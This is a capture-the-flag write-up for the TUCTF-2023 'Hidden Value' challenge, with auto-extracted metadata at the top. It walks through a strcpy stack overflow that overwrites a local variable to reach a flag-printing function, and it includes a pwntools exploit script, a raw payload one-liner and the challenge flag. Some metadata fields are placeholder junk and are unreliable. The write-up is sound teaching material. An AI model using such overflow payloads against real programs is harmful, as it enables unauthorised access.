---
title: "Hidden Value"
contest: "TUCTF-2023"
year: "2023"
difficulty: "medium"
vuln_type: "pwn_stack"
attack_chain: "text → ┌──(vein㉿vein)-[~/tuctf/pwn_hidden-value]"
key_payload: "CTF{pr4cti4l_buffer_overrun} / from pwn import *"
one_liner: "Hidden Value"
lesson: "|"
quality: "medium"
full_path: "TUCTF-2023-Hidden Value.full.md"
meta_path: "TUCTF-2023-Hidden Value.meta.md"
images_removed: true
images_removed_count: 0
schema_version: "v3.1.0-GitHub-Import"
summary: "Hidden Value"
category: "misc"
time_required: "medium"
difficulty_score: 3
code_blocks_count: 9
images_count: 0
last_verified: "2026-09-24"
contest_type: "open"
wp_url: "https://github.com/V3innn/ctf-writeups/blob/main/TUCTF-2023/pwn_hidden_value/README.md"
wp_author: "V3innn"
reasoning_chain:
  - "触发点: GitHub 仓库批量入库（V3innn-ctf）"
  - "假设: 内容真实（来自 GitHub 公开仓库，未审计）"
  - "动作: 启发式提取 frontmatter + 5 段占位推理链"
  - "观察: P1-D 可用 LLM 重抽 reasoning_chain 提升质量"
  - "下一步: 后续用 LLM 提取完整 5 段推理链 / 工具 / 失败尝试"
failed_attempts:
  - "未尝试 (占位 - 待 GitHub 原始 WP 补充)"
key_observations:
  - "仓库结构清晰: V3innn-ctf"
  - "内容来源: GitHub 公开 writeup 集合"
  - "可能与已有 WP 重复（同名不同比赛）"
prerequisites:
  - "对应比赛方向的基础知识"
  - "对应工具的基本使用"
---

# Hidden Value

# Hidden Value

## Challenge Description
```text
Easy

There's a hidden value in this program, can you find it?
nc chal.tuctf.com 30011
```

## Protections
The NX is enabled so can't execute shellcode on the stack but it won't bother us
```console
┌──(vein㉿vein)-[~/tuctf/pwn_hidden-value]
└─$ checksec hidden-value 
[*] '/home/vein/tuctf/pwn_hidden-value/hidden-value'
    Arch:     amd64-64-little
    RELRO:    Partial RELRO
    Stack:    No canary found
    NX:       NX enabled
    PIE:      No PIE (0x400000)
```

## First Look
We run the program and that what it looks like:
```console
┌──(vein㉿vein)-[~/tuctf/pwn_hidden-value]
└─$ ./hidden-value            
Enter your name: leo
Hello, leo
! Nothing special happened.
```
## Static Analysis in Ghidra

We open the program in Ghidra and we go directly to main to see what is happening
```c

undefined8 main(void)

{
  char local_78 [112];
  
  setvbuf(stdin,(char *)0x0,2,0);
  setvbuf(stdout,(char *)0x0,2,0);
  printf("Enter your name: ");
  fgets(local_78,100,stdin);
  greet_user(local_78);
  return 0;
}
```
We see that after we insert our name in the program,one function is called with it as function's input -> greet_user(local_78);

```c
void greet_user(char *param_1)

{
  char local_38 [44];
  int local_c;
  
  local_c = 0x12345678;
  strcpy(local_38,param_1);
  if (local_c == L'\xdeadbeef') {
    hidden_command();
  }
  else {
    printf("Hello, %s! Nothing special happened.\n",local_38);
  }
  return;
}
```

```c
void hidden_command(void)

{
  char local_78 [104];
  FILE *local_10;
  
  puts("Congratulations! You have executed the hidden command.");
  local_10 = fopen("flag","r");
  fgets(local_78,100,local_10);
  printf("The flag is: %s\n",local_78);
  return;
}
```
Here is the problem. We don't have immediately in the main a buffer overflow but in the buffer of main will cause a bof in greet_user() cause in the
first one the buffer size is 112 and the others is 44. So after 44 bytes we have a bof and we can overwrite the value of local c to deadbeef to execute
hidden_command() funtion that will give us the flag

## Exploitation

Here is the python script

```python
#!/usr/bin/env python3
from pwn import *

p = process('./hidden-value')  # local now cause i'm doing the writeup long time after the ctf :) 
#p = remote('chal.tuctf.com', 30011) 
param = 0xdeadbeef # the word that we want to inject to execute hidden_command() and take the flag
padding = b'a' * 44

payload = flat(
	padding,
	param
	)

p.sendline(payload)
print(p.recvall())
```

```console
┌──(vein㉿vein)-[~/tuctf/pwn_hidden-value]
└─$ ./exploit.py
[+] Starting local process './hidden-value': pid 2908
[+] Receiving all data: Done (109B)
[*] Stopped process './hidden-value' (pid 2908)
b'Enter your name: Congratulations! You have executed the hidden command.\nThe flag is: fake{fl4g_f0r_t3st1ng}\n\n'
```

I also made manual payload for fun
```console
┌──(vein㉿vein)-[~/tuctf/pwn_hidden-value]
└─$ python2 -c print"'a' * 44 + '\xef\xbe\xad\xde'"> payload

┌──(vein㉿vein)-[~/tuctf/pwn_hidden-value]
└─$ ./hidden-value < payload                                
Enter your name: Congratulations! You have executed the hidden command.
The flag is: fake{fl4g_f0r_t3st1ng}

zsh: segmentation fault  ./hidden-value < payload
```

The original flag was: TUCTF{pr4cti4l_buffer_overrun}








